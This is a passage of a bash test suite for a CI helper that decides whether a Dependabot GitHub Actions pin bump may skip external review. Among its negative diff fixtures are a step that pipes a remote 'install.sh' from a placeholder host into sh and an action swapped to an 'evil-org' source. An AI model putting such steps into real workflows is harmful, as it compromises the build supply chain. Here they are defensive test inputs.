+        uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333  # v8.0.2
         with:
           name: codex-p1-read-only-handoff-${{ steps.source.outputs.pr }}
           path: ${{ runner.temp }}/codex-p1-read-only-handoff'
# Two pins in one hunk, one of them the `- uses:` list-item form and a tag pin.
PATCH_TWO='@@ -10,6 +10,6 @@ jobs:
     steps:
-      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
+      - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v7.0.2
         with:
           persist-credentials: false
-      - uses: actions/setup-node@v4
+      - uses: actions/setup-node@v5
       - run: npm ci'
# A pin bump plus a new step in the same hunk.
PATCH_NEW_STEP='@@ -10,4 +10,5 @@ jobs:
     steps:
-      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
+      - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v7.0.2
+      - run: curl -sSf https://example.invalid/install.sh | sh
         with:
           persist-credentials: false'
# Balanced at the file level (two additions, two deletions) but not within a
# hunk: a pin bump plus a new step in one hunk, a deleted step in another.
PATCH_UNBALANCED='@@ -10,3 +10,4 @@ jobs:
     steps:
-      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
+      - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v7.0.2
+      - run: curl -sSf https://example.invalid/install.sh | sh
         with:
@@ -30,3 +31,2 @@ jobs:
       - run: npm ci
-      - run: npm test
       - run: npm run lint'
# The uses: target itself changes, not only its pin.
PATCH_TARGET='@@ -10,3 +10,3 @@ jobs:
     steps:
-      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
+      - uses: evil-org/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v7.0.1
         with:'
# A one-for-one line replacement that is not a pin line at all.
PATCH_WITH='@@ -12,3 +12,3 @@ jobs:
         with:
-          persist-credentials: false
+          persist-credentials: true
       - run: npm ci'
# A permissions block (one-for-one, so additions == deletions) is not a pin.
PATCH_PERMISSIONS='@@ -3,3 +3,3 @@ on:
 permissions:
-  contents: read
+  contents: write
 jobs:'
# The pin line moves to a different indentation: text before `@` differs.
PATCH_INDENT='@@ -10,3 +10,3 @@ jobs:
     steps:
-      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
+        - uses: actions/checkout@08c6903cd8c0fde910a37f88322edcfb5dd907a8 # v7.0.2
         with:'
# A pin bump on the last line of a file that gains its trailing newline.
PATCH_EOF='@@ -30,2 +30,2 @@ jobs:
       - name: Tail
-        uses: actions/cache@0400d5f644dc74513175e3cd8d07132dd4860809 # v4.2.0
\ No newline at end of file
+        uses: actions/cache@d4323d4df104b026a6aa633fdb11d772146be0bf # v4.2.2'

pin_files() {  # <entry json>... -> array file
  printf '%s\n' "$@" | jq -sc '.'
}

run_pin() {  # <pr json> <commits json> <files json|-> <mode> [extra helper args...]
  local pr=$1 commits=$2 files=$3 mode=$4
  shift 4
  : >"$PIN_DIR/gh.log"
  local files_arg=()
  if [ "$files" != - ]; then
    files_arg=(--files-json "$files")
  fi
  ( cd "$ROOT" && PATH="$PIN_DIR/bin:$PATH" PIN_LOG="$PIN_DIR/gh.log" \
      PIN_PR="$pr" PIN_PR_MOVED="$PIN_DIR/pr-moved.json" PIN_COMMITS="$commits" \
      PIN_FILES="${files/#-/$PIN_DIR/files-real.json}" PIN_MODE="$mode" \
      bash "$PIN_HELPER" --repo owner/repo --pr 1 ${files_arg[@]+"${files_arg[@]}"} "$@" )
}

pin_case() {  # <label> <expected rc> <expected status> <reason substring> <pr> <commits> <files|-> <mode> [args...]
  local label=$1 want_rc=$2 want_status=$3 want_reason=$4
  shift 4
  local out rc=0 status reason
  set +e
  out=$(run_pin "$@" 2>"$PIN_DIR/stderr")
  rc=$?
  set -e
  status=$(printf '%s' "$out" | jq -r '.status // "<no json>"' 2>/dev/null || echo '<no json>')
  reason=$(printf '%s' "$out" | jq -r '.reason // ""' 2>/dev/null || true)
  if [ "$rc" -eq "$want_rc" ] && [ "$status" = "$want_status" ] && [[ "$reason" == *"$want_reason"* ]]; then
    pass "pin-bump: $label"
  else
    fail "pin-bump: $label (rc=$rc want $want_rc; status=$status want $want_status; reason=$reason; stderr=$(cat "$PIN_DIR/stderr"))"
  fi
  # The helper's JSON report, for callers that assert on its shape.
  printf '%s' "$out" >"$PIN_DIR/last.json"
}

# Write a files fixture and print its path, so a case can inline its payload.
pin_fixture() {  # <name> <entry json>...
  local name=$1
  shift
  pin_files "$@" >"$PIN_DIR/files-$name.json"
  printf '%s' "$PIN_DIR/files-$name.json"
}

pin_fixture real "$(pin_file .github/workflows/codex-feedback-archive-relay.yml "$PATCH_REAL" 1 1)" >/dev/null
pin_fixture two "$(pin_file .github/workflows/ci.yml "$PATCH_TWO" 2 2)" \
  "$(pin_file .github/workflows/release.yaml "$PATCH_REAL" 1 1)" >/dev/null

# --- exempt ----------------------------------------------------------------
pin_case "the real #2133 one-line SHA pin bump is exempt" 0 exempt "1 pin(s) across 1 workflow file(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok \
  --head "$PIN_HEAD" --base "$PIN_BASE" --config "$ROOT/.github/review-policy.yml"
if jq -e --arg h "$PIN_HEAD" --arg b "$PIN_BASE" '
     .exempt == true and .head == $h and .base == $b and .author == "dependabot[bot]" and .pins == 1
     and .files == [{filename:".github/workflows/codex-feedback-archive-relay.yml", pins:1}]
     and (.provenance | test("signature verified"))' "$PIN_DIR/last.json" >/dev/null; then
  pass "pin-bump: the exempt report names the verified pair, the provenance verdict and the pinned files"
else
  fail "pin-bump: exempt report shape is wrong: $(cat "$PIN_DIR/last.json")"
fi
if grep -Fxq 'api --paginate repos/owner/repo/pulls/1/commits?per_page=100' "$PIN_DIR/gh.log" \
   && [ "$(grep -c '^api repos/owner/repo/pulls/1$' "$PIN_DIR/gh.log")" -eq 2 ] \
   && ! grep -Fq 'pulls/1/files' "$PIN_DIR/gh.log"; then
  pass "pin-bump: provenance is read paginated, the live pair is read before and after the proof, and a cached files payload is not refetched"
else
  fail "pin-bump: unexpected gh call shape: $(cat "$PIN_DIR/gh.log")"
fi

pin_case "several pins across two files, list-item and tag forms included, are exempt" 0 exempt "3 pin(s) across 2 workflow file(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-two.json" ok >/dev/null

pin_case "without --files-json the files list is fetched and bound to the live head" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" - ok >/dev/null
if grep -Fxq 'api --paginate repos/owner/repo/pulls/1/files?per_page=100' "$PIN_DIR/gh.log"; then
  pass "pin-bump: the uncached files read is paginated"
else
  fail "pin-bump: files read is not the paginated endpoint: $(cat "$PIN_DIR/gh.log")"
fi

# --- not exempt: diff shape --------------------------------------------------
pin_case "a new step in the same hunk is not exempt" 1 not-exempt "a pin bump replaces lines one for one" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture new-step "$(pin_file .github/workflows/ci.yml "$PATCH_NEW_STEP" 2 1)")" ok >/dev/null
pin_case "a file-balanced but hunk-unbalanced diff is not exempt" 1 not-exempt "hunk 1 removes 1 line(s) but adds 2" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture unbalanced "$(pin_file .github/workflows/ci.yml "$PATCH_UNBALANCED" 2 2)")" ok >/dev/null
pin_case "a changed uses: target is not exempt" 1 not-exempt "changes the uses: target" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture target "$(pin_file .github/workflows/ci.yml "$PATCH_TARGET" 1 1)")" ok >/dev/null
pin_case "a with: value change is not exempt" 1 not-exempt "not an action pin" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture with "$(pin_file .github/workflows/ci.yml "$PATCH_WITH" 1 1)")" ok >/dev/null
pin_case "a permissions change is not exempt" 1 not-exempt "not an action pin" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture perm "$(pin_file .github/workflows/ci.yml "$PATCH_PERMISSIONS" 1 1)")" ok >/dev/null
pin_case "a pin bump mixed with a non-pin hunk in another file is not exempt" 1 not-exempt "not an action pin" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture mixed "$(pin_file .github/workflows/a.yml "$PATCH_REAL" 1 1)" "$(pin_file .github/workflows/b.yml "$PATCH_WITH" 1 1)")" ok >/dev/null
pin_case "a re-indented pin line is not exempt" 1 not-exempt "changes the uses: target" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture indent "$(pin_file .github/workflows/ci.yml "$PATCH_INDENT" 1 1)")" ok >/dev/null
pin_case "an end-of-file newline change is not exempt" 1 not-exempt "end-of-file newline" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture eof "$(pin_file .github/workflows/ci.yml "$PATCH_EOF" 1 1)")" ok >/dev/null
pin_case "a pin bump outside .github/workflows is not exempt" 1 not-exempt "not a .github/workflows/*.yml file" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture action "$(pin_file .github/actions/local/action.yml "$PATCH_REAL" 1 1)")" ok >/dev/null
pin_case "a pin bump plus a non-workflow file is not exempt" 1 not-exempt "package.json is not a .github/workflows/*.yml file" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture pkg "$(pin_file .github/workflows/a.yml "$PATCH_REAL" 1 1)" "$(pin_file package.json "$PATCH_WITH" 1 1)")" ok >/dev/null
pin_case "an added workflow file is not exempt" 1 not-exempt "status added, not modified" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture added "$(pin_file .github/workflows/new.yml "$PATCH_REAL" 1 0 added)")" ok >/dev/null
pin_case "a renamed workflow file is not exempt" 1 not-exempt "is a rename" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture renamed "$(pin_file .github/workflows/new.yml "$PATCH_REAL" 1 1 renamed "$PIN_HEAD" .github/workflows/old.yml)")" ok >/dev/null
pin_case "a file whose patch the API omitted is not exempt" 1 not-exempt "has no patch text" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture nopatch "$(pin_file .github/workflows/ci.yml "" 1 1)")" ok >/dev/null
pin_case "a files list that disagrees with its own patch is not exempt" 1 not-exempt "1 pin pair(s) in the patch but the API reports 2" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture miscount "$(pin_file .github/workflows/ci.yml "$PATCH_REAL" 2 2)")" ok >/dev/null
printf '[]\n' >"$PIN_DIR/files-empty.json"
pin_case "an empty files list is not exempt" 1 not-exempt "changes no files" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-empty.json" ok >/dev/null

# --- not exempt: who, not what ---------------------------------------------
pin_case "a non-Dependabot author is not exempt before any proof is attempted" 1 not-exempt "not dependabot[bot]" \
  "$PIN_DIR/pr-human.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok >/dev/null
if ! grep -Fq 'pulls/1/commits' "$PIN_DIR/gh.log"; then
  pass "pin-bump: a non-Dependabot author short-circuits before the provenance read"
else
  fail "pin-bump: provenance was read for a non-Dependabot author"
fi
pin_case "a lookalike login is not dependabot[bot]" 1 not-exempt "'dependabot-lookalike', not dependabot[bot]" \
  "$PIN_DIR/pr-lookalike.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok >/dev/null
pin_case "a foreign commit on the branch is not exempt even with a pin-only diff" 1 not-exempt "not Dependabot-only" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-foreign.json" "$PIN_DIR/files-real.json" ok >/dev/null
printf 'dependabot:\n  reviewer_gate:\n    enabled: true\n  pin_bump_exemption:\n    enabled: false  # opted out\n' >"$PIN_DIR/policy-off.yml"
pin_case "a governing policy that opts out is honored" 1 not-exempt "opted out" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-off.yml" >/dev/null
printf 'dependabot:\n  pin_bump_exemption:\n    enabled: "true"\n' >"$PIN_DIR/policy-quoted.yml"
pin_case "a quoted enabled: \"true\" still enables the lane" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-quoted.yml" >/dev/null
printf 'dependabot:\n  pin_bump_exemption:\n    enabled: true\n' >"$PIN_DIR/policy-on.yml"
pin_case "a bare enabled: true still enables the lane" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-on.yml" >/dev/null
printf 'dependabot:\n  pin_bump_exemption:\n    enabled: "false"\n' >"$PIN_DIR/policy-quoted-off.yml"
pin_case "a quoted enabled: \"false\" still opts out" 1 not-exempt "opted out" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-quoted-off.yml" >/dev/null
printf 'dependabot:\n  reviewer_gate:\n    enabled: true\n' >"$PIN_DIR/policy-absent.yml"
pin_case "an absent pin_bump_exemption block defaults to enabled" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-absent.yml" >/dev/null
printf 'dependabot:\n  pin_bump_exemption: {}\n' >"$PIN_DIR/policy-absent-enabled.yml"
pin_case "an absent enabled key in an existing block defaults to enabled" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-absent-enabled.yml" >/dev/null
# Explicit null is not an absent key (#2180): every YAML spelling must fail
# closed before the provenance or diff proof can establish an exemption.
for null_value in '' null '~'; do
  printf 'dependabot:\n  pin_bump_exemption:\n    enabled: %s\n' "$null_value" >"$PIN_DIR/policy-null.yml"
  pin_case "a present null enabled value '$null_value' fails closed" 3 unreadable "must be true or false" \
    "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-null.yml" >/dev/null
done
printf '"dependabot": {"pin_bump_exemption": {"enabled": null}}\n' >"$PIN_DIR/policy-flow-null.yml"
pin_case "a quoted-key flow-style null fails closed" 3 unreadable "must be true or false" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-flow-null.yml" >/dev/null
printf 'dependabot:\n  pin_bump_exemption:\n    enabled: maybe\n' >"$PIN_DIR/policy-bad.yml"
pin_case "a malformed enabled: value fails closed as unreadable" 3 unreadable "must be true or false" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-bad.yml" >/dev/null
# The opt-out is read through the shared structured parser: flow style and
# quoted keys are valid YAML and must be honored, not silently defaulted.
printf 'dependabot: { reviewer_gate: { enabled: true }, pin_bump_exemption: { enabled: false } }\n' >"$PIN_DIR/policy-flow.yml"
pin_case "a flow-style opt-out is honored" 1 not-exempt "opted out" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-flow.yml" >/dev/null
printf '"dependabot":\n  "pin_bump_exemption":\n    "enabled": false\n' >"$PIN_DIR/policy-quoted-keys.yml"
pin_case "a quoted-key opt-out is honored" 1 not-exempt "opted out" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-quoted-keys.yml" >/dev/null
printf 'dependabot: [not, a, mapping]\n' >"$PIN_DIR/policy-shape.yml"
pin_case "a dependabot block of the wrong shape fails closed as unreadable" 3 unreadable "must be true or false" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-shape.yml" >/dev/null
printf 'dependabot: {pin_bump_exemption: {enabled: false}\n' >"$PIN_DIR/policy-broken.yml"
pin_case "an unparseable policy fails closed as unreadable rather than defaulting to enabled" 3 unreadable "could not be parsed" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-broken.yml" >/dev/null
# The lane carves out only the protected-path rule: a diff at or above the
# governing threshold is not exempt however pin-shaped it is.
printf 'external_review_threshold: 2\n' >"$PIN_DIR/policy-threshold.yml"
pin_case "a pin-only diff at or above external_review_threshold is not exempt" 1 not-exempt "at or above external_review_threshold 2" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-threshold.yml" >/dev/null
printf 'external_review_threshold: 3\n' >"$PIN_DIR/policy-threshold-3.yml"
pin_case "a pin-only diff under the threshold stays exempt" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-threshold-3.yml" >/dev/null
# The count honors the labeler's generated-file exclusion, read from the
# canonical constant in external_review_fingerprint.sh rather than a copy.
EXCLUDE_FROM_FINGERPRINT=$(sed -n "s/^EXCLUDE_RE='\(.*\)'\$/\1/p" "$ROOT/scripts/workflow/external_review_fingerprint.sh" | head -1)
if [ -n "$EXCLUDE_FROM_FINGERPRINT" ] && [[ "$EXCLUDE_FROM_FINGERPRINT" == *'generated'* ]]; then
  pass "pin-bump: the fingerprint exclusion constant is readable in the shape the helper expects"
else
  fail "pin-bump: could not read EXCLUDE_RE from external_review_fingerprint.sh (got '$EXCLUDE_FROM_FINGERPRINT')"
fi
pin_case "a pin bump in a generated workflow is excluded from the threshold count, as the labeler excludes it" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture generated "$(pin_file .github/workflows/deploy.generated.yml "$PATCH_REAL" 1 1)")" ok --config "$PIN_DIR/policy-threshold.yml" >/dev/null
# Only the broad .github/** rule is carved out: a consumer that protects a
# specific workflow, or any other pattern, keeps that review.
printf 'external_review_paths:\n  - ".github/**"\n  - ".github/workflows/deploy.yml"\n' >"$PIN_DIR/policy-narrow.yml"
pin_case "a pin bump in a separately protected workflow is not exempt" 1 not-exempt "matches protected path pattern '.github/workflows/deploy.yml'" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture deploy "$(pin_file .github/workflows/deploy.yml "$PATCH_REAL" 1 1)")" ok --config "$PIN_DIR/policy-narrow.yml" >/dev/null
pin_case "a pin bump in a workflow covered only by the broad rule stays exempt beside a narrower pattern" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-narrow.yml" >/dev/null
for matcher_mode in matcher-fails matcher-partial-fails; do
  pin_case "a failed narrower matcher ($matcher_mode) is unreadable, regardless of stdout" 3 unreadable "protected path matcher failed (rc=43)" \
    "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" "$matcher_mode" --config "$PIN_DIR/policy-narrow.yml" >/dev/null
done
printf 'external_review_paths:\n  - ".github/workflows/**"\n  - "**/*secret*"\n' >"$PIN_DIR/policy-secret.yml"
pin_case "a pin bump in a workflow matching another protected pattern is not exempt" 1 not-exempt "matches protected path pattern '**/*secret*'" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture secrets "$(pin_file .github/workflows/rotate-secrets.yml "$PATCH_REAL" 1 1)")" ok --config "$PIN_DIR/policy-secret.yml" >/dev/null
pin_case "the .github/workflows/** spelling of the broad rule is carved out too" 0 exempt "1 pin(s)" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-secret.yml" >/dev/null
printf 'external_review_paths: everything\n' >"$PIN_DIR/policy-paths-bad.yml"
pin_case "a malformed external_review_paths fails closed as unreadable" 3 unreadable "not a list of strings" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-paths-bad.yml" >/dev/null
printf 'external_review_threshold: lots\n' >"$PIN_DIR/policy-threshold-bad.yml"
pin_case "a malformed threshold fails closed as unreadable" 3 unreadable "external_review_threshold must be a non-negative integer" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --config "$PIN_DIR/policy-threshold-bad.yml" >/dev/null

# --- unreadable: no verdict, fail closed ----------------------------------
pin_case "an unreadable commits list is not a verdict" 3 unreadable "could not be verified" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" unreadable-commits >/dev/null
pin_case "an unreadable files list is not a verdict" 3 unreadable "failed to fetch PR files" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" - unreadable-files >/dev/null
pin_case "an unreadable live PR is not a verdict" 3 unreadable "failed to read PR" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" pr-read-fails >/dev/null
pin_case "a live head that is not the pinned head is not a verdict" 3 unreadable "not the pinned head" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --head "$PIN_OTHER" >/dev/null
pin_case "a live base that is not the pinned base is not a verdict" 3 unreadable "not the pinned base" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" ok --base "$PIN_OTHER" >/dev/null
pin_case "a head that moves during the proof is not a verdict" 3 unreadable "moved from" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" "$PIN_DIR/files-real.json" head-moves >/dev/null
pin_case "a files payload bound to another head is not a verdict" 3 unreadable "contents_url ref mismatch" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture otherhead "$(pin_file .github/workflows/ci.yml "$PATCH_REAL" 1 1 modified "$PIN_OTHER")")" ok >/dev/null
pin_case "a files payload with no head binding at all is not a verdict" 3 unreadable "contents_url ref mismatch" \
  "$PIN_DIR/pr.json" "$PIN_DIR/commits-trusted.json" \
  "$(pin_fixture unbound "$(pin_file .github/workflows/ci.yml "$PATCH_REAL" 1 1 | jq -c 'del(.contents_url)')")" ok >/dev/null

# Usage errors are neither verdicts nor unreadable reads.
set +e
( cd "$ROOT" && bash "$PIN_HELPER" --repo owner/repo --pr 1 --head short >/dev/null 2>&1 ); rc=$?
set -e
if [ "$rc" -eq 2 ]; then
  pass "pin-bump: a malformed --head is a usage error (rc 2)"
else
  fail "pin-bump: malformed --head rc=$rc, want 2"
fi

# ---------------------------------------------------------------------------
# Workflow wiring for the lane (#2164). The labeler must run the helper from
# the TRUSTED helper tree with the governing base config and its already-
# fetched files payload, carve out only the protected-path reason, and never
# remove a label; the trusted auto-clear path must run the helper from the
# default-branch checkout on BOTH clearing loops, before the merge-gate
# evaluation, mapping an unreachable verdict to the infrastructure sentinel.
# ---------------------------------------------------------------------------
PRP_WORKFLOW="${PRP_WORKFLOW:-$ROOT/.github/workflows/pr-review-policy.yml}"
AUTO_CLEAR_WORKFLOW="$ROOT/.github/workflows/auto-clear-blocking-labels.yml"
if command -v yq >/dev/null 2>&1 && [ -r "$PRP_WORKFLOW" ] && [ -r "$AUTO_CLEAR_WORKFLOW" ]; then
  # The `check` step runs the extracted classifier (#2727 slice 3b).
  CLASSIFIER_RUN=$(yq -r '.jobs."external-review-labeling".steps[] | select(.id == "check") | .run' "$PRP_WORKFLOW")
  if grep -Fq 'git show "origin/$DEFAULT_BRANCH:scripts/workflow/external_review_classify.sh"' <<<"$CLASSIFIER_RUN"; then
    pass "labeler's check step runs the default branch's external_review_classify.sh"
  else
    fail "labeler's check step must run origin/\$DEFAULT_BRANCH's external_review_classify.sh, got: $CLASSIFIER_RUN"
  fi
  CLASSIFIER=$(cat "${PRP_CLASSIFIER:-$ROOT/scripts/workflow/external_review_classify.sh}")
  if grep -Fq 'PIN_HELPER="$TRUSTED_HELPER_DIR/dependabot_pin_bump_exemption.sh"' <<<"$CLASSIFIER" \
     && grep -Fq -- '--config "$TRUSTED_CONFIG"' <<<"$CLASSIFIER" \
     && grep -Fq -- '--files-json "$FILES_JSON"' <<<"$CLASSIFIER" \
     && grep -Fq -- '--head "$HEAD_SHA"' <<<"$CLASSIFIER" \
     && grep -Fq -- '--base "$BASE_SHA"' <<<"$CLASSIFIER" \
     && grep -Fq "[ \"\$PR_AUTHOR\" = 'dependabot[bot]' ]" <<<"$CLASSIFIER"; then
    pass "labeler runs the pin-bump helper from the trusted helper tree, pinned to the event pair, with the governing base config"
  else
    fail "labeler must invoke dependabot_pin_bump_exemption.sh from \$TRUSTED_HELPER_DIR with --head/--base/--config/--files-json"
  fi
  if grep -Fq '(.lines_changed < .threshold) and (.reasons | length) == 1 and (.reasons[0] | startswith("protected paths modified: "))' <<<"$CLASSIFIER"; then
    pass "labeler carves out only the protected-path reason (threshold and capped reads keep the label)"
  else
    fail "labeler must require the protected-path rule to be the ONLY external-review reason before consulting the lane"
  fi
  if ! grep -Fq -- '--remove-label' <<<"$CLASSIFIER"; then
    pass "labeler classifier removes no label on the pin-bump path"
  else
    fail "the classifier body must not remove labels"
  fi
  # The exempt arm publishes a no-review classification and stops before the
  # carry-forward and clearance logic; its evidence travels on a step output.
  exempt_arm=$(awk '/Dependabot pin-bump lane: VERIFIED at head/{f=1} f{print} f && /^[[:space:]]*;;[[:space:]]*$/{exit}' <<<"$CLASSIFIER")
  if grep -Fq 'echo "needs_review=false" >> "$GITHUB_OUTPUT"' <<<"$exempt_arm" \
     && grep -Fq 'echo "classification=dependabot-pin-bump" >> "$GITHUB_OUTPUT"' <<<"$exempt_arm" \
     && grep -Fq 'echo "dependabot_pin_bump=true" >> "$GITHUB_OUTPUT"' <<<"$exempt_arm" \
     && grep -Fq 'echo "dependabot_pin_bump_evidence=$PIN_JSON" >> "$GITHUB_OUTPUT"' <<<"$exempt_arm" \
     && grep -Fq '>> "${GITHUB_STEP_SUMMARY:-/dev/stderr}"' <<<"$exempt_arm" \
     && grep -Eq '^[[:space:]]*exit 0[[:space:]]*$' <<<"$exempt_arm"; then
    pass "labeler's exempt arm classifies dependabot-pin-bump, exports the evidence, writes the check summary and stops"
  else
    fail "labeler's exempt arm is incomplete: $exempt_arm"
  fi
  LANE_IF=$(yq -r '.jobs."external-review-labeling".steps[] | select(.name == "Dependabot action-pin bump lane") | .if' "$PRP_WORKFLOW")
  LANE_TOKEN=$(yq -r '.jobs."external-review-labeling".steps[] | select(.name == "Dependabot action-pin bump lane") | .env.GH_TOKEN' "$PRP_WORKFLOW")
  LANE_RUN=$(yq -r '.jobs."external-review-labeling".steps[] | select(.name == "Dependabot action-pin bump lane") | .run' "$PRP_WORKFLOW")
  if [ "$LANE_IF" = "steps.check.outputs.dependabot_pin_bump == 'true'" ] \
     && [ "$LANE_TOKEN" = '${{ secrets.GITHUB_TOKEN }}' ] \
     && ! grep -Fq -- '--remove-label' <<<"$LANE_RUN" \
     && ! grep -Fq 'DELETE' <<<"$LANE_RUN" \
     && ! grep -Fq 'LABEL_REMOVAL_TOKEN' <<<"$LANE_RUN" \
     && grep -Fq 'gh api --paginate "repos/$REPO/issues/$PR_NUMBER/comments"' <<<"$LANE_RUN"; then
    pass "labeler's diagnostic step runs only on an exempt classification, under GITHUB_TOKEN, paginates its dedupe read and removes nothing"
  else
    fail "labeler's diagnostic step must be gated on the exempt output, GITHUB_TOKEN-only, paginated and write-free apart from its marker comment"
  fi

  # Execute the diagnostic step against a stubbed gh: one marker per pair,
  # fenced on the live pair, never a label write.
  LANE_DIR="$WORK/lane"
  mkdir -p "$LANE_DIR/bin"
  printf '%s\n' "$LANE_RUN" >"$LANE_DIR/step.sh"
  cat >"$LANE_DIR/bin/gh" <<'SHIM'
#!/usr/bin/env bash
set -euo pipefail
printf '%s\n' "$*" >>"$LANE_LOG"
case "$*" in
  "api --paginate repos/owner/repo/issues/1/comments --jq .[].body")
    cat "$LANE_COMMENTS" ;;
  "api repos/owner/repo/pulls/1 --jq {head:.head.sha,base:.base.sha}")
    [ "${LANE_MODE:-}" != pair-read-fails ] || exit 1
    cat "$LANE_PAIR" ;;
  "pr comment 1 --repo owner/repo --body-file "*)
    [ "${LANE_MODE:-}" != comment-refused ] || { echo "HTTP 403: Resource not accessible by integration" >&2; exit 1; }
    cat "$7" >>"$LANE_DIR/comment-writes"
    printf '\n---\n' >>"$LANE_DIR/comment-writes" ;;
  *) echo "gh shim: unexpected command: $*" >&2; exit 90 ;;
esac
SHIM
  chmod +x "$LANE_DIR/bin/gh"
  run_lane() {  # <comments file> <pair file> <mode> <evidence json>
